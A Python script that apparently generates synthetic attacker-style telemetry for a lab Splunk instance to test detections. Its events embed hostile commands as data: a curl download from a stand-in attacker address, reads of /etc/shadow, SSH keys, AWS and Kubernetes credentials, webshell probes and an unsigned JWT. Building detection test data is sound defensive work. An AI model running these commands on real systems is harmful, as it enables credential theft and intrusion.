#!/usr/bin/env python3
"""Synthetic ARTEX-style telemetry for testing the anti-artex detections.

Nothing is attacked. The script only writes JSON events (and can post them to a
Splunk HTTP Event Collector) that look like the web, endpoint and sign-in
activity described in public ARTEX reporting, mixed with benign background.

  python3 simulator/generate_logs.py --out sim_out
  ARTEX_SIM_HEC_TOKEN=... python3 simulator/generate_logs.py \
      --hec-url https://splunk.lab.example:8088 --index artex_sim

Install splunk/TA-artex-sim so the sourcetypes map to the CIM data models.
All addresses are from documentation ranges (RFC 5737) and are not real hosts.
"""
import argparse
import json
import os
import random
import ssl
import sys
import time
import urllib.request

ATTACKER = "198.51.100.23"      # strings + burst
ATTACKER2 = "198.51.100.77"     # paced requests
SPRAYER = "203.0.113.50"        # password spray
SCANNER = "203.0.113.9"         # low-confidence only (Nuclei-like)
WEB = "web01.lab.example"
SITE = "shop.lab.example"
BROWSER = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36"

events = []  # (sourcetype, epoch, dict)


def add(st, t, **f):
    events.append((st, round(t, 3), f))


def web(t, src, url, ua, status, action="allowed", method="GET"):
    add("artex:sim:web", t, src=src, dest=WEB, site=SITE, url=url, http_user_agent=ua,
        status=status, action=action, http_method=method, bytes_out=random.randint(200, 9000))


def build(now, rng):
    start = now - 14 * 60  # everything lands inside the last 15 minutes

    # --- benign background -------------------------------------------------
    pages = ["/", "/products", "/cart", "/login", "/static/app.js", "/static/site.css", "/api/items?page=2"]
    for i in range(300):
        web(start + rng.uniform(0, 840), "192.0.2.%d" % rng.randint(10, 60), rng.choice(pages), BROWSER, 200)

    # --- signals 1-3: should raise the notable -----------------------------
    t = start + 30
    web(t, ATTACKER, "/uploads/cl1217.jsp", BROWSER, 404)
    web(t + 2, ATTACKER, "/uploads/f1219a.jsp?c=whoami", BROWSER, 200)         # 2xx -> critical
    web(t + 4, ATTACKER, "/static/artex-probe-48213.txt", "artex-readonly/1.0", 404)
    web(t + 6, ATTACKER, "/api/health", "artex-auth-pentest", 200)
    web(t + 8, ATTACKER, "/", "Mozilla/5.0 (spa-api-recon)", 200)
    web(t + 10, ATTACKER, "/zzz-nonexistent-xyz123", BROWSER, 404)
    web(t + 12, ATTACKER, "/oauth/callback?state=notvalidb64", BROWSER, 400)
    web(t + 14, ATTACKER, "/api/me?token=eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbiJ9.", BROWSER, 401)

    # --- signals 4-5: risk only --------------------------------------------
    web(t + 20, SCANNER, "/redirect?u=https%3A%2F%2Fwebhook.site%2F3f1c", "Nuclei - Open-source project", 302)
    web(t + 22, SCANNER, "/fetch?url=http://c9a.oast.fun/", "Nuclei - Open-source project", 200)
    web(t + 24, SCANNER, "/", "norma/0.4", 200)

    # --- request burst: 150 distinct URLs, mostly 404, in one minute -------
    b = start + 120
    b -= b % 60  # align to a minute boundary so it lands in one bucket
    words = ["admin", "backup", "config", "old", "test", "dev", "api", "v1", "v2", "debug", "tmp", "db", "export", "logs", "private"]
    for i in range(150):
        web(b + i * 0.38, ATTACKER, "/%s/%s-%03d" % (rng.choice(words), rng.choice(words), i), "curl/8.4.0",
            200 if i % 15 == 0 else 404)

    # --- app discovery with a tool user agent ------------------------------
    for i, p in enumerate(["/static/app.js.map", "/static/vendor.js.map", "/swagger/v1/swagger.json", "/openapi.json",
                           "/api-docs", "/.env", "/config.js", "/graphql"]):
        web(b + 70 + i, ATTACKER, p, "python-requests/2.32.3", 200 if i < 3 else 404)

    # --- decoy path: should raise the decoy notable ------------------------
    web(b + 90, ATTACKER, "/internal-api/v0/keys.json", "python-requests/2.32.3", 200)

    # --- paced requests: 1 per second for 10 minutes -----------------------
    p0 = start + 200
    p0 -= p0 % 600  # align to a 10-minute bucket
    if p0 + 600 > now:
        p0 -= 600
    for i in range(600):
        web(p0 + i, ATTACKER2, "/api/items?id=%d" % (1000 + i), BROWSER, 200)

    # --- web server spawning a burst of commands ---------------------------
    c0 = start + 300
    c0 -= c0 % 300
    cmds = ["cmd.exe /c whoami", "cmd.exe /c ipconfig /all", "cmd.exe /c net user", "cmd.exe /c net localgroup administrators",
            "cmd.exe /c systeminfo", "cmd.exe /c tasklist", "cmd.exe /c dir C:\\inetpub\\wwwroot", "cmd.exe /c type C:\\inetpub\\wwwroot\\web.config",
            "powershell.exe -c Get-Process", "powershell.exe -c Get-ChildItem Env:", "cmd.exe /c netstat -ano",
            "curl.exe -s -o C:\\Windows\\Temp\\u.bin http://198.51.100.23/u.bin"]
    for i, c in enumerate(cmds):
        add("artex:sim:process", c0 + 5 + i * 8, dest=WEB, user="IIS APPPOOL\\shop", parent_process_name="w3wp.exe",
            process_name=c.split()[0], process=c, process_id=4000 + i, action="allowed")

    # --- secret sweep on a Linux app server --------------------------------
    s0 = start + 600
    s0 -= s0 % 600
    if s0 + 60 > now:
        s0 -= 600
    for i, c in enumerate(["cat /etc/shadow", "cat /home/deploy/.ssh/id_rsa", "cat /home/deploy/.aws/credentials",
                           "cat /home/deploy/.kube/config", "cat /var/www/app/.env"]):
        add("artex:sim:process", s0 + 3 + i * 4, dest="app02.lab.example", user="www-data", parent_process_name="php-fpm",
            process_name="sh", process="sh -c " + c, process_id=9000 + i, action="allowed")

    # --- host artefact -----------------------------------------------------
    add("artex:sim:process", s0 + 40, dest="app02.lab.example", user="www-data", parent_process_name="sh",
        process_name="artex-exec-wrap", process="/usr/local/bin/artex-exec-wrap --task 17", process_id=9100, action="allowed")

    # --- script files written into the web root ----------------------------
    for i in range(3):
        add("artex:sim:filesystem", c0 + 110 + i * 5, dest=WEB, user="IIS APPPOOL\\shop", action="created",
            file_name="s%04d.aspx" % (i + 1), file_path="C:\\inetpub\\wwwroot\\uploads\\s%04d.aspx" % (i + 1))

    # --- password spray: 40 users failing from one source in a minute ------
    a0 = start + 420
    a0 -= a0 % 60
    for i in range(40):
        add("artex:sim:auth", a0 + i * 1.2, src=SPRAYER, dest="sso.lab.example", user="user%02d@lab.example" % i,
            app="sso", action="failure", signature="Invalid username or password")
    add("artex:sim:auth", a0 + 55, src=SPRAYER, dest="sso.lab.example", user="user17@lab.example", app="sso",
        action="success", signature="Sign-in succeeded")


def write_files(out):
    os.makedirs(out, exist_ok=True)
    handles = {}
    for st, t, f in sorted(events, key=lambda e: e[1]):
        name = st.split(":")[-1] + ".json"
        if name not in handles:
            handles[name] = open(os.path.join(out, name), "w")
        h = handles[name]
        h.write(json.dumps(dict(time=t, **f)) + "\n")
    for h in handles.values():
        h.close()
    return sorted(handles)


def send_hec(url, token, index, verify):
    ctx = None if verify else ssl._create_unverified_context()
    body = "\n".join(json.dumps({"time": t, "sourcetype": st, "index": index, "host": "artex-sim", "event": f})
                     for st, t, f in events).encode()
    req = urllib.request.Request(url.rstrip("/") + "/services/collector/event", data=body,
                                 headers={"Authorization": "Splunk " + token})
    with urllib.request.urlopen(req, context=ctx, timeout=60) as r:
        return r.status


def main():
    ap = argparse.ArgumentParser(description="Generate synthetic ARTEX-style telemetry (no attack is performed).")
    ap.add_argument("--out", default="sim_out", help="folder for JSON files (default: sim_out)")
    ap.add_argument("--hec-url", help="Splunk HEC base URL; token is read from ARTEX_SIM_HEC_TOKEN")
    ap.add_argument("--index", default="main", help="index for HEC events (default: main)")
    ap.add_argument("--insecure", action="store_true", help="skip TLS verification for a lab HEC with a self-signed cert")
    ap.add_argument("--seed", type=int, default=7)
    a = ap.parse_args()

    build(time.time(), random.Random(a.seed))
    files = write_files(a.out)
    print("wrote %d events to %s: %s" % (len(events), a.out, ", ".join(files)))
    if a.hec_url:
        token = os.environ.get("ARTEX_SIM_HEC_TOKEN")
        if not token:
            sys.exit("set ARTEX_SIM_HEC_TOKEN to send to HEC")
        print("HEC response:", send_hec(a.hec_url, token, a.index, not a.insecure))


if __name__ == "__main__":
    main()
